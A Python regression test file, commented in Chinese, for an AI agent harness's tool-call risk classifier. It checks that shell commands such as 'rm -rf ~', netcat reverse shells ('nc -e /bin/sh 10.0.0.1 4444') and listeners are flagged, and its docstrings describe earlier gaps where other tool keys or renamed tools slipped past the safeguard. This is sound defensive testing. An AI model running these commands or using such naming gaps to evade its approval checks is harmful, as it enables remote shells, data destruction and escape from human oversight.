# -*- coding: utf-8 -*-
"""分类器安全规则回归（2026-11-07 新增）。

修的是什么
----------
`classifier.py` 是风险等级的唯一来源，但它原来有两个结构性缺口：

1. **只认 `run_shell` / `run_shell_bg` 的 `command` 键**。`safe_run` 用的是
   `cmd`、`sec_run` 用的是 `tool` + `args`，命令内容根本没进规则匹配 ——
   实测同一串 `rm -rf ~`：`run_shell` 判 dangerous，`safe_run` 判 safe（P0）。

2. **`nc` 家族只认孤立的 `-l`**，`-lp` / `-lvp` / `-lnvp` 这些合并写法全漏；
   而反弹 shell 的 `-e` / `-c` / `--exec` 在任何一层都没有规则。

这次把命令文本入口统一成 `_cmd_text()`（只对执行面工具按值扫描），并补规则。
本文件锁死三件事，防止以后回退：

  - 执行面工具身份齐全（`safe_run` / `sec_run` 不再落到兜底 safe）；
  - `nc` 反弹 shell 是 critical、监听（含合并写法）是 dangerous；
  - 数据类工具（`write_file` / `apply_patch` / `data_set`）的正文**不**参与匹配。
"""
import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _testpath import ROOT  # noqa: E402,F401

from xlly_harness.safety import classifier  # noqa: E402


def _lv(tool, args):
    return classifier.classify(tool, args)[0]


def _ex(tool, args):
    return classifier.classify_ex(tool, args)


class CmdTextEntryTest(unittest.TestCase):
    """命令文本入口：三种参数键都要能取到值。"""

    def test_run_shell_command(self):
        self.assertEqual(_lv("run_shell", {"command": "rm -rf ~"}), "dangerous")

    def test_run_shell_bg_command(self):
        # 入口重构不能把 run_shell_bg 弄丢
        self.assertEqual(_lv("run_shell_bg", {"command": "rm -rf ~"}), "dangerous")

    def test_safe_run_cmd(self):
        # [P0 回归] 改前这里是 safe
        self.assertEqual(_lv("safe_run", {"cmd": "rm -rf ~"}), "dangerous")

    def test_sec_run_tool_plus_args(self):
        # sec_run 的命令文本在 tool + args 两段里
        self.assertEqual(_lv("sec_run", {"tool": "nc",
                                         "args": "-lvp 4444 -e /bin/sh"}),
                         "critical")

    def test_non_cmd_tool_returns_empty(self):
        self.assertEqual(classifier._cmd_text("write_file",
                                              {"content": "rm -rf ~"}), "")

    def test_empty_command_stays_base_level(self):
        self.assertEqual(_lv("safe_run", {}), "safe")
        self.assertEqual(_lv("sec_run", {}), "safe")


class ReboundShellTest(unittest.TestCase):
    """反弹 shell：无歧义的攻击形态，一律 critical。"""

    def test_nc_dash_e(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "nc -e /bin/sh 10.0.0.1 4444"}),
                         "critical")

    def test_nc_dash_c(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "nc -c /bin/sh 10.0.0.1 4444"}),
                         "critical")

    def test_ncat_long_exec(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "ncat --exec /bin/sh -l 4444"}),
                         "critical")

    def test_netcat_name(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "netcat -e /bin/bash 10.0.0.1 9001"}),
                         "critical")

    def test_safe_run_rebound_shell(self):
        self.assertEqual(_lv("safe_run", {"cmd":
                                          "nc -e /bin/sh 10.0.0.1 4444"}),
                         "critical")

    def test_reason_mentions_rebound(self):
        _, reason = classifier.classify("run_shell",
                                        {"command": "nc -e /bin/sh 1.2.3.4 4444"})
        self.assertIn("反弹", reason)


class ListenerTest(unittest.TestCase):
    """监听端口：dangerous（原 caution 在 max_risk=caution 下会直接放行）。"""

    def test_plain_dash_l(self):
        self.assertEqual(_lv("run_shell", {"command": "nc -l 4444"}),
                         "dangerous")

    def test_merged_forms(self):
        for cmd in ("nc -lp 4444", "nc -lvp 4444", "nc -lnvp 4444",
                    "ncat -lvp 4444", "netcat -lp 4444"):
            with self.subTest(cmd=cmd):
                self.assertEqual(_lv("run_shell", {"command": cmd}),
                                 "dangerous")

    def test_listener_is_not_critical(self):
        # 只监听、不执行命令，不该被打成 critical
        self.assertEqual(_lv("run_shell", {"command": "nc -lvp 4444"}),
                         "dangerous")

    def test_plain_connect_stays_safe(self):
        self.assertEqual(_lv("run_shell", {"command": "nc -v 10.0.0.1 443"}),
                         "safe")


class TcpdumpTest(unittest.TestCase):
    """抓包落盘：-w 会把明文凭据留在磁盘上。"""

    def test_dash_w_is_dangerous(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "tcpdump -w /tmp/cap.pcap -i any"}),
                         "dangerous")

    def test_merged_dash_w(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "tcpdump -nw /tmp/out.pcap"}),
                         "dangerous")

    def test_tcpdump_without_w_stays_safe(self):
        self.assertEqual(_lv("run_shell", {"command": "tcpdump -i any"}),
                         "safe")


class NiktoTest(unittest.TestCase):
    """nikto：双用途，给 caution 级别 + 强制询问，不硬拒。"""

    def test_level_is_caution(self):
        self.assertEqual(_lv("run_shell", {"command": "nikto -h 10.0.0.1"}),
                         "caution")

    def test_force_ask(self):
        self.assertTrue(_ex("run_shell", {"command": "nikto -h 10.0.0.1"})
                        ["force_ask"])

    def test_sec_run_force_ask(self):
        self.assertTrue(_ex("sec_run", {"tool": "nikto",
                                        "args": "-h http://192.168.1.10"})
                        ["force_ask"])


class DataToolsNotScannedTest(unittest.TestCase):
    """数据类工具的正文不参与规则匹配 —— 防止"存着 nc -e 的脚本被误杀"。"""

    def test_write_file_content_not_scanned(self):
        self.assertEqual(_lv("write_file", {
            "path": "notes.txt",
            "content": "nc -e /bin/sh 10.0.0.1 4444",
        }), "safe")

    def test_apply_patch_content_not_scanned(self):
        self.assertEqual(_lv("apply_patch", {
            "path": "a.py",
            "patch": "- nc -e /bin/sh 1.2.3.4 4444",
        }), "safe")

    def test_data_set_value_not_scanned(self):
        self.assertEqual(_lv("data_set", {
            "key": "x",
            "value": "tcpdump -w /tmp/a.pcap",
        }), "safe")

    def test_edit_file_content_not_scanned(self):
        self.assertEqual(_lv("edit_file", {
            "path": "notes.txt",
            "content": "rm -rf ~",
        }), "safe")


class BenignCommandsTest(unittest.TestCase):
    """常见正常命令不能被新规则误伤。"""

    def test_ls(self):
        self.assertEqual(_lv("run_shell", {"command": "ls -la /tmp"}), "safe")

    def test_nc_without_exec_or_listen(self):
        self.assertEqual(_lv("run_shell", {"command":
                                           "nc -v -w 3 10.0.0.1 443"}),
                         "safe")

    def test_git_commit_message_containing_nc(self):
        # 选项跨过 `&&` / `;` 时不该串到下一条命令
        self.assertEqual(_lv("run_shell", {"command":
                                           "git commit -m 'fix nc handler' "
                                           "&& grep -c error log.txt"}),
                         "safe")

    def test_safe_run_ls(self):
        self.assertEqual(_lv("safe_run", {"cmd": "ls -la"}), "safe")


class ConsistencyTest(unittest.TestCase):
    """classify_ex 的等级不能低于 classify（它内部复用 classify，只能升）。"""

    def test_ex_level_not_lower(self):
        cases = [
            ("run_shell", {"command": "nc -lvp 4444"}),
            ("safe_run", {"cmd": "rm -rf ~"}),
            ("sec_run", {"tool": "nmap", "args": "-sT 192.168.1.1"}),
            ("write_file", {"path": "a.txt", "content": "nc -e x"}),
        ]
        for tool, args in cases:
            with self.subTest(tool=tool, args=args):
                lv = classifier.LEVELS[_lv(tool, args)]
                ex = classifier.LEVELS[_ex(tool, args)["level"]]
                self.assertGreaterEqual(ex, lv)


class UnregisteredToolRiskTest(unittest.TestCase):
    """[2026-11-09 修·实跑审计 H9] 未登记 = 最高风险，不再"不认识就当安全"。

    反向证明两件事：
      · 编造一个绝不存在的工具名，必须是 critical（而不是旧实现的 safe）；
      · 同批日常工具仍按登记值走，不被这道收紧误伤。
    """

    def test_unknown_tool_is_critical(self):
        self.assertEqual(_lv("brand_new_tool_xyz", {}), "critical")

    def test_unknown_tool_reason_is_user_visible(self):
        _lvl, why = classifier.classify("brand_new_tool_xyz", {})
        self.assertIn("未登记", why)
        self.assertIn("brand_new_tool_xyz", why)

    def test_unknown_tool_is_not_registered(self):
        self.assertFalse(classifier.is_registered("brand_new_tool_xyz"))
        self.assertTrue(classifier.is_registered("read_file"))
        self.assertTrue(classifier.is_registered("write_file"))
        self.assertTrue(classifier.is_registered("run_shell"))

    def test_registered_basics_stay_safe(self):
        for tool, args in (("read_file", {"path": "a.txt"}),
                           ("write_file", {"path": "a.txt", "content": "x"}),
                           ("edit_file", {"path": "a.txt", "content": "x"}),
                           ("apply_patch", {"path": "a.py", "patch": "x"}),
                           ("data_set", {"key": "k", "value": "v"}),
                           ("run_shell", {"command": "ls -la"}),
                           ("run_shell_bg", {"command": "ls -la"})):
            with self.subTest(tool=tool):
                self.assertEqual(_lv(tool, args), "safe")

    def test_prefix_alone_does_not_grant_safe(self):
        # `read_` 前缀曾被 is_readonly() 当作只读兜底；前缀不是显式登记，
        # 不能据此免批（否则"换个名字就绕过"与本轮漏洞同源）。
        self.assertEqual(_lv("read_brand_new_thing", {}), "critical")


if __name__ == "__main__":
    unittest.main(verbosity=2)
